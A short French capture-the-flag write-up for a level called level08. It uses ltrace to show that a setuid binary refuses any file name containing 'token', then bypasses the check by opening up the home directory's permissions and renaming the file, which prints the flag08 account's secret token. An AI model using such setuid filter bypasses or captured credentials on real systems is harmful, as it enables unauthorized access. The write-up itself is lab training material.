# Fichiers et Permissions

```bash
$> pwd
/home/user/level08
$> ls -la
-rwsr-s---+ 1 flag08  level08 8617 Mar  5  2016 level08*
-rw-------  1 flag08  flag08    26 Mar  5  2016 token
```

On trouve 2 fichiers d'interet:

Un executable (level08) avec droits suid flag08.
Un fichier de 26 octets lisible uniquement par flag08.

On peut supposer que token contient le flag et qu'on doit reussir a le lire.


# Analyse du fichier

```bash
$> ./level08
./level08 [file to read]
$> ./level08 token
You may not access 'token'
$> ltrace ./level08 token
__libc_start_main(0x8048554, 2, 0xbffff7d4, 0x80486b0, 0x8048720 <unfinished ...>
strstr("token", "token")                                                              = "token"
printf("You may not access '%s'\n", "token"You may not access 'token'
)                                          = 27
exit(1 <unfinished ...>
+++ exited (status 1) +++
```

On repere un appel a strstr. Cette fonction se charge de trouver une substring dans une string.
Le but ici est donc de reperer "token" dans "token", c'est a dire le nom du fichier.
On peut supposer qu'il s'agit d'une securite (tres facilement contournable).


# Solution

On peut simplement modifier le nom du fichier token.

```bash
$> chmod 777 .
$> mv token etagere
$> ./level08 etagere
quif5eloekouj29ke0vouxean
```

Il est necessaire de se donner les droits d'ecriture sur notre home pour changer le nom du fichier.
Il nous suffit ensuite de se connecter au user flag08 et de lancer getflag.